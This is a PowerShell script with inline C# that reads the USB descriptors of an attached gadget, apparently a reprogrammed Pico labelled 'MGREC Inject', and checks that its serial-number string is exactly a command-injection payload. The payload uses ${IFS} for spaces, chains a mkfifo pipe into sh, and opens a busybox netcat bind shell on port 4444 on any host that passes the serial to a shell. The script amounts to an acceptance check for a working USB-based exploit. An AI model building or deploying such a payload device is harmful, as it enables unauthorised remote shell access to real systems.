$ErrorActionPreference = 'Stop'

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Text;

public static class UsbDesc
{
    static Guid HubGuid = new Guid("f18a0e88-c30c-11d0-8815-00a0c906bed8");

    [StructLayout(LayoutKind.Sequential)]
    struct SP_DEVICE_INTERFACE_DATA
    {
        public uint cbSize;
        public Guid InterfaceClassGuid;
        public uint Flags;
        public IntPtr Reserved;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct SP_DEVINFO_DATA
    {
        public uint cbSize;
        public Guid ClassGuid;
        public uint DevInst;
        public IntPtr Reserved;
    }

    [DllImport("setupapi.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern IntPtr SetupDiGetClassDevs(ref Guid g, IntPtr en, IntPtr hwnd, uint flags);

    [DllImport("setupapi.dll", SetLastError = true)]
    static extern bool SetupDiEnumDeviceInterfaces(IntPtr h, IntPtr devInfo, ref Guid g, uint idx, ref SP_DEVICE_INTERFACE_DATA d);

    [DllImport("setupapi.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool SetupDiGetDeviceInterfaceDetail(IntPtr h, ref SP_DEVICE_INTERFACE_DATA d, IntPtr detail, uint detailSize, out uint required, IntPtr devInfo);

    [DllImport("setupapi.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool SetupDiGetDeviceInterfaceDetail(IntPtr h, ref SP_DEVICE_INTERFACE_DATA d, IntPtr detail, uint detailSize, out uint required, ref SP_DEVINFO_DATA devInfo);

    [DllImport("setupapi.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool SetupDiGetDeviceInstanceId(IntPtr h, ref SP_DEVINFO_DATA devInfo, StringBuilder id, uint idSize, out uint required);

    [DllImport("setupapi.dll", SetLastError = true)]
    static extern bool SetupDiDestroyDeviceInfoList(IntPtr h);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern IntPtr CreateFile(string path, uint access, uint share, IntPtr sa, uint disp, uint flags, IntPtr tmpl);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool DeviceIoControl(IntPtr h, uint ioctl, byte[] inBuf, uint inLen, byte[] outBuf, uint outLen, out uint returned, IntPtr ov);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool CloseHandle(IntPtr h);

    // IOCTL_USB_GET_DESCRIPTOR_FROM_NODE_CONNECTION = 0x220410
    public static byte[] GetDescriptor(string hubInstanceId, uint port, byte descType, byte descIndex, ushort langId, ushort length)
    {
        IntPtr h = SetupDiGetClassDevs(ref HubGuid, IntPtr.Zero, IntPtr.Zero, 0x12);
        if (h == (IntPtr)(-1)) throw new Exception("SetupDiGetClassDevs failed");
        try
        {
            for (uint i = 0; ; i++)
            {
                var ifd = new SP_DEVICE_INTERFACE_DATA();
                ifd.cbSize = (uint)Marshal.SizeOf(typeof(SP_DEVICE_INTERFACE_DATA));
                if (!SetupDiEnumDeviceInterfaces(h, IntPtr.Zero, ref HubGuid, i, ref ifd)) break;

                uint req;
                SetupDiGetDeviceInterfaceDetail(h, ref ifd, IntPtr.Zero, 0, out req, IntPtr.Zero);
                IntPtr buf = Marshal.AllocHGlobal((int)req);
                try
                {
                    Marshal.WriteInt32(buf, IntPtr.Size == 8 ? 8 : 6);
                    var did = new SP_DEVINFO_DATA();
                    did.cbSize = (uint)Marshal.SizeOf(typeof(SP_DEVINFO_DATA));
                    if (!SetupDiGetDeviceInterfaceDetail(h, ref ifd, buf, req, out req, ref did)) continue;
                    string path = Marshal.PtrToStringUni(IntPtr.Add(buf, 4));

                    var sb = new StringBuilder(512);
                    uint need;
                    if (!SetupDiGetDeviceInstanceId(h, ref did, sb, 512, out need)) continue;
                    if (!string.Equals(sb.ToString(), hubInstanceId, StringComparison.OrdinalIgnoreCase)) continue;

                    IntPtr fh = CreateFile(path, 0xC0000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero);
                    if (fh == (IntPtr)(-1)) throw new Exception("CreateFile hub failed err=" + Marshal.GetLastWin32Error());
                    try
                    {
                        byte[] r = new byte[12 + length];
                        BitConverter.GetBytes(port).CopyTo(r, 0);
                        r[4] = 0x80;                      // bmRequest: device-to-host, standard
                        r[5] = 6;                         // bRequest: GET_DESCRIPTOR
                        BitConverter.GetBytes((ushort)((descType << 8) | descIndex)).CopyTo(r, 6);
                        BitConverter.GetBytes(langId).CopyTo(r, 8);
                        BitConverter.GetBytes(length).CopyTo(r, 10);
                        uint ret;
                        if (!DeviceIoControl(fh, 0x220410, r, (uint)r.Length, r, (uint)r.Length, out ret, IntPtr.Zero))
                            throw new Exception("IOCTL failed err=" + Marshal.GetLastWin32Error());
                        if (ret <= 12) throw new Exception("short response: " + ret);
                        byte[] d = new byte[ret - 12];
                        Array.Copy(r, 12, d, 0, d.Length);
                        return d;
                    }
                    finally { CloseHandle(fh); }
                }
                finally { Marshal.FreeHGlobal(buf); }
            }
            throw new Exception("hub not found: " + hubInstanceId);
        }
        finally { SetupDiDestroyDeviceInfoList(h); }
    }
}
'@

$dev = Get-PnpDevice -PresentOnly | Where-Object { $_.InstanceId -like 'USB\VID_0525&PID_A4A7\*' -and $_.Class -eq 'USB' } | Select-Object -First 1
if (-not $dev) { Write-Host 'DEVICE NOT PRESENT (already unplugged?)'; exit 1 }
Write-Host ('Device: ' + $dev.InstanceId)
Write-Host ('Status: ' + $dev.Status)

$parent = (Get-PnpDeviceProperty -InstanceId $dev.InstanceId -KeyName 'DEVPKEY_Device_Parent').Data
$port   = (Get-PnpDeviceProperty -InstanceId $dev.InstanceId -KeyName 'DEVPKEY_Device_Address').Data
Write-Host ('Parent hub: ' + $parent + '   Port: ' + $port)
Write-Host ''

function Hex([byte[]]$b) { ($b | ForEach-Object { $_.ToString('X2') }) -join ' ' }

# 1. Device descriptor (18 bytes)
$dd = [UsbDesc]::GetDescriptor($parent, [uint32]$port, 1, 0, 0, 18)
Write-Host ('DeviceDescriptor: ' + (Hex $dd))
$expected = [byte[]](0x12,0x01,0x00,0x02,0xEF,0x02,0x01,0x40,0x25,0x05,0xA7,0xA4,0x00,0x01,0x01,0x02,0x03,0x01)
$ddMatch = $true
for ($i = 0; $i -lt 18; $i++) { if ($dd[$i] -ne $expected[$i]) { $ddMatch = $false } }
Write-Host ('  vs original Pico: ' + $(if ($ddMatch) { 'BYTE-IDENTICAL' } else { 'DIFFERS' }))
Write-Host ''

# 2. Configuration descriptor (full)
$cfg = [UsbDesc]::GetDescriptor($parent, [uint32]$port, 2, 0, 0, 256)
Write-Host ('ConfigDescriptor (' + $cfg.Length + ' bytes): ' + (Hex $cfg))
Write-Host ''

# 3. String descriptors 1=manufacturer 2=product 3=serial
$strings = @{}
foreach ($idx in 1,2,3) {
    $s = [UsbDesc]::GetDescriptor($parent, [uint32]$port, 3, [byte]$idx, 0x0409, 256)
    $txt = [System.Text.Encoding]::Unicode.GetString($s, 2, $s.Length - 2)
    $strings[$idx] = $txt
    Write-Host ('String[' + $idx + '] raw: ' + (Hex $s))
    Write-Host ('String[' + $idx + '] text (' + $txt.Length + ' chars): [' + $txt + ']')
    Write-Host ''
}

$payload = ';mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|/bin/busybox${IFS}nc${IFS}-l${IFS}-p${IFS}4444>/tmp/f;#'
Write-Host '=== FINAL CHECKS ==='
Write-Host ('Manufacturer == "MGREC":        ' + ($strings[1] -ceq 'MGREC'))
Write-Host ('Product == "MGREC Inject":      ' + ($strings[2] -ceq 'MGREC Inject'))
Write-Host ('Serial == payload (case-exact): ' + ($strings[3] -ceq $payload))
Write-Host ('Serial length: ' + $strings[3].Length + ' (limit 115)')